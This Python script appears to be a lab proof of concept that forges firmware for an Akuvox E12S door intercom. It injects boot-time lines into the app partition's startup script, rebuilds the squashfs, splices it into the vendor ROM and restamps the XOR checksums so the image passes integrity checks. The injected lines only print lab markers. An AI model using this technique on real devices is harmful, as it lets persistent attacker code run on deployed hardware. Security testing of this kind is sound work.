#!/usr/bin/env python3
"""B03-30: forge an Akuvox E12S MORR image from the vendor image (no key needed).

  forge.py <vendor.rom> <app_tree> <out_dir>

out_dir gets
  app_forged/        copy of the appfs tree with 3 lines injected after the shebang of scripts/app.sh
  appfs_forged.sqfs  rebuilt appfs (xz, 128 KiB blocks, like the vendor image)
  forged.rom         vendor rom with partition 5 (appfs) replaced, XOR checksums restamped
  tampered.rom       same body as forged.rom, but the stored checksums left as in the vendor image
"""
import os, shutil, struct, subprocess, sys

rom_path, app_tree, out = sys.argv[1:4]
os.makedirs(out, exist_ok=True)
MARK = ('# LAB-B03-30: lines injected by the forge script (not present in the vendor appfs)\n'
        'echo "LAB-B03-30 FORGED-APPFS: line from the attacker-built partition executed (uid $(id -u), uptime $(cut -d. -f1 /proc/uptime)s)" > /dev/console\n'
        'echo "LAB-B03-30 FORGED-APPFS ran" > /tmp/lab_forged_appfs\n'
        '\n')


def wxor(buf):
    v = 0
    for w in struct.unpack('<%dI' % (len(buf) // 4), buf):
        v ^= w
    return v


rom = bytearray(open(rom_path, 'rb').read())
APPFS_OFF, TAPR4 = 0x43D074, 0x13C
assert rom[:4] == b'MORR' and rom[APPFS_OFF:APPFS_OFF + 4] == b'hsqs' and rom[TAPR4:TAPR4 + 4] == b'TAPR'
assert struct.unpack_from('<I', rom, TAPR4 + 0x28)[0] == APPFS_OFF

tree = os.path.join(out, 'app_forged')
if not os.path.isdir(tree):
    shutil.copytree(app_tree, tree, symlinks=True)
appsh = os.path.join(tree, 'scripts', 'app.sh')
src = open(appsh, 'rb').read()
assert b'LAB-B03-30' not in src and src.startswith(b'#! /bin/sh\n')
# the vendor script has an `exit 0` in the middle (everything below is dead code), so the
# injected lines go right after the shebang, where they run on every boot
open(appsh, 'wb').write(b'#! /bin/sh\n' + MARK.encode() + src[len(b'#! /bin/sh\n'):])
sqfs = os.path.join(out, 'appfs_forged.sqfs')
if os.path.exists(sqfs):
    os.remove(sqfs)
r = subprocess.run(['mksquashfs', tree, sqfs, '-noappend', '-no-progress', '-comp', 'xz', '-b', '131072', '-all-root', '-no-exports', '-no-xattrs', '-mkfs-time', '1661231804', '-all-time', '1661231804'],  # vendor mkfs time -> reproducible image
                   stdout=subprocess.PIPE, stderr=subprocess.STDOUT, text=True)
print(r.stdout[-600:])
assert r.returncode == 0
new = open(sqfs, 'rb').read()
pad = (-len(new)) % 4096
body = bytes(rom[:APPFS_OFF]) + new + bytes(pad)
print('vendor appfs partition: %#x bytes ; forged squashfs: %#x (%d) bytes, padded to %#x' % (
    struct.unpack_from('<I', rom, TAPR4 + 0x20)[0], len(new), len(new), len(new) + pad))
assert struct.unpack_from('<I', rom, TAPR4 + 0x20)[0] != len(new) + pad or True
forged = bytearray(body)
struct.pack_into('<I', forged, TAPR4 + 0x20, len(new) + pad)          # TAPR[4] partition size
rom_size = len(forged) - 0x8C
struct.pack_into('<I', forged, 0x24, rom_size)                          # rom_size
# order matters: the body checksum field (0x28) lies inside the header checksum's range [0x0C,0x8C)
struct.pack_into('<I', forged, 0x28, wxor(forged[0x8C:0x8C + (rom_size // 4) * 4]))  # body checksum
struct.pack_into('<I', forged, 0x08, wxor(forged[0x0C:0x8C]))          # header checksum (last)
open(os.path.join(out, 'forged.rom'), 'wb').write(forged)
tampered = bytearray(forged)
struct.pack_into('<I', tampered, 0x08, struct.unpack_from('<I', rom, 0x08)[0])   # vendor header checksum still valid? no: rom_size changed
struct.pack_into('<I', tampered, 0x28, struct.unpack_from('<I', rom, 0x28)[0])   # vendor body checksum (stale)
open(os.path.join(out, 'tampered.rom'), 'wb').write(tampered)
tampered2 = bytearray(forged)
struct.pack_into('<I', tampered2, 0x28, struct.unpack_from('<I', rom, 0x28)[0])  # vendor body checksum (stale)
struct.pack_into('<I', tampered2, 0x08, wxor(tampered2[0x0C:0x8C]))             # header consistent -> only the body checksum is wrong
open(os.path.join(out, 'tampered_body.rom'), 'wb').write(tampered2)
print('forged.rom        %d bytes  hdr_sum=%08X body_sum=%08X' % (len(forged), struct.unpack_from('<I', forged, 8)[0], struct.unpack_from('<I', forged, 0x28)[0]))
print('tampered.rom      %d bytes  hdr_sum=%08X body_sum=%08X (both stale)' % (len(tampered), struct.unpack_from('<I', tampered, 8)[0], struct.unpack_from('<I', tampered, 0x28)[0]))
print('tampered_body.rom %d bytes  hdr_sum=%08X body_sum=%08X (body stale)' % (len(tampered2), struct.unpack_from('<I', tampered2, 8)[0], struct.unpack_from('<I', tampered2, 0x28)[0]))
